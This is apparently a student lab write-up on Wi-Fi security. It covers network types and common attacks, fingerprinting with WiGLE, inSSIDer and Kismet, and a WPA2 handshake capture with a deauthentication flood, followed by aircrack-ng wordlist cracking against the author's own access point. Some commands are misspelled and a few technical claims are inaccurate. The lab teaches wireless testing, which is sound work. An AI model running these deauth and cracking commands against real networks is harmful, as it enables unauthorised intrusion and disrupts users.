### 1. Learn the basic working of Wi-Fi and its types with various types of attacks on it.
* Wi-Fi, short for Wireless Fidelity, is a wireless networking technology that allows devices to communicate with each other without the use of physical cables. Wi-Fi uses radio waves to transmit data between devices and access points, which are connected to a wired network.
* There are several types of Wi-Fi networks, including:
   
   - **Wireless Personal Area Network (WPAN)**: WPAN is a short-range wireless network that typically covers a range of a few meters. Examples of WPAN technologies include Bluetooth and Near Field Communication (NFC).

   - **Wireless Local Area Network (WLAN)**: WLAN is a wireless network that covers a larger area than WPAN, typically up to a few hundred meters. WLAN is commonly used in homes, offices, and public places such as airports, cafes, and libraries.

   - **Wireless Metropolitan Area Network (WMAN)**: WMAN is a wireless network that covers a larger area than WLAN, typically several kilometers. Examples of WMAN technologies include WiMAX and LTE.

   - **Wireless Wide Area Network (WWAN)**: WWAN is a wireless network that covers a very large area, typically spanning across countries or even continents. Examples of WWAN technologies include cellular networks such as 3G, 4G, and 5G.

* Despite its convenience, Wi-Fi is susceptible to various types of attacks, including:

   - **Eavesdropping**: Eavesdropping involves intercepting and reading Wi-Fi traffic. This type of attack can be carried out using software such as packet sniffers.

   - **Man-in-the-Middle (MitM) attacks**: In a MitM attack, an attacker intercepts Wi-Fi traffic and alters it before forwarding it to its intended destination. This can allow the attacker to steal sensitive information such as login credentials.

   - **Rogue access points**: A rogue access point is an unauthorized Wi-Fi access point that is set up to mimic a legitimate access point. Users who connect to a rogue access point can unwittingly give an attacker access to their sensitive information.

   - **Denial of Service (DoS) attacks**: A DoS attack involves overwhelming a Wi-Fi network with traffic to the point that it becomes unavailable to legitimate users.

   - **Password cracking**: Password cracking involves using software to guess a Wi-Fi network's password. This can allow an attacker to gain access to the network and its connected devices.

### 2. Perform Wi-Fi fingerprinting using Wigile, Inssider, and Kismet.

**WiFi fingerprint**- Wi-Fi fingerprinting is an approach to indoor asset tracking where the location and base station ID (BSSID) of each Wi-Fi access point (AP) in a building is recorded as part of a survey. An asset tag then scans the Wi-Fi environment and reports the list of Wi-Fi APs and their associated signal strengths.

**WiGLE:**

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/19a87d92-364c-4695-843d-1814c4f9d8d5)

**inSSIDer:**

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/2bfb58f7-4419-4b33-9870-75e51575f2ef)

**Kismet:**

Turn on monitor mode of wifi card using this command `sudo airmon-ng start wlan0`.

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/f3d69645-7f1c-4cef-af6a-51967d497eb0)

- Then launch KISMET using this command kismet -c wlanomon

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/7609a6ed-4ae1-467e-8fcd-1ac3557f1e4c)

- Go to localhost:2501 to view kismet page and create a account with custome password. Here, we created username= kismet and password= kismet.

### 3. Create an Access point with any Wi-Fi encryption standard and start testing the security of that connection using any Wi-Fi security testing tools, which should include (Aircrack-Ng, Wifite, not limited). Try to capture the 4-way handshake using these methods.

Start monitor mode using the command airmon-ng start wlan0.

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/03b57137-e662-4bf7-a75f-7b56e75ea0e8)

Now capture wireless traffic using airdump-ng wlan0.

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/20ad1e76-c8d8-41c7-8e3a-472a5d7370d3)

Use airdump-ng --bssid EA:B0:9F:4A:50 -c 5 --write WPAcrack wlan0, it will capture all the files include .pcap and store file to the present directory which can later be used for bruteforce the password.

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/a01c4d96-0faa-40fe-8915-0bb3d8788c0f)

Airplay-ng deauth airplay-ng --deauth 100 -a EA:B0:9F:4A:50 wlan0.

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/f5d55353-9797-4a92-9dc3-2cad8c546fcb)

4 way handshake during the deauth process.

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/b0d5d1c2-49e1-4b5e-ba1b-4510e9b645f1)

### 4. After capturing the required files for testing, use dictionary generation and password cracking tools to crack the Wi-Fi password

a. You must use an existing word file to crack the password.
b. Also you have to create your dictionary file for cracking the passwords.
c. Keep 3 different types of passwords for your Wi-Fi to test it. Simple, medium, and complex passwords can be used for testing. Simple can be a dictionary word, medium can be of dictionary word with some numbers, and complex can be generated from any password generator online.

* Password = c6dp6m2k
* First, we try to crack a hard password which was set as password for the wifi AP named realme 10 pro 5g.
* command used aircrack-ng WPAcrack-03.cap  -w /usr/share/wordlists/rockyou.txt

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/05a544dc-d5ab-41bb-abf2-76cfafa3eda0)

* Weak password can be cracked in less time using aircrack-ng.
* aircrack-ng testt.cap -w /usr/share/wordlists/rockyou.txt

![image](https://github.com/ddeepika42/CYBERLAB_5/assets/59677495/51ba76f4-0885-4c47-b67c-b27ff916a36f)

### 6. Learn the protocol level working of WPA3 and how it differs from WPA2.

* WPA3 (Wi-Fi Protected Access III) is a security protocol for wireless networks and is the successor to WPA2. It was introduced in 2018 and provides stronger security for Wi-Fi networks. The main differences between WPA3 and WPA2 are in the protocol level working and the encryption algorithms used.

* WPA3 uses a new encryption algorithm called "Simultaneous Authentication of Equals" (SAE) which replaces the "Pre-Shared Key" (PSK) authentication used in WPA2. SAE is a more secure method of authentication that protects against offline attacks by using a "password-equivalent" value that is never transmitted over the network.

* Another significant change in WPA3 is the introduction of a new security feature called "Protected Management Frames" (PMF). PMF protects against certain types of attacks that can be used to disrupt Wi-Fi networks, such as deauthentication attacks.

* In terms of the protocol level working, WPA3 also introduces improvements in the key exchange process. WPA2 uses the "four-way handshake" to establish a secure connection between a device and an access point. However, this method is vulnerable to attacks such as the "KRACK" (Key Reinstallation Attack) which exploits weaknesses in the key exchange process. WPA3 uses a new key exchange process called "Dragonfly" which is more secure and resistant to attacks.

* In summary, the main differences between WPA3 and WPA2 are the encryption algorithm used for authentication, the introduction of Protected Management Frames, and improvements to the key exchange process. These changes make WPA3 a more secure protocol for wireless networks.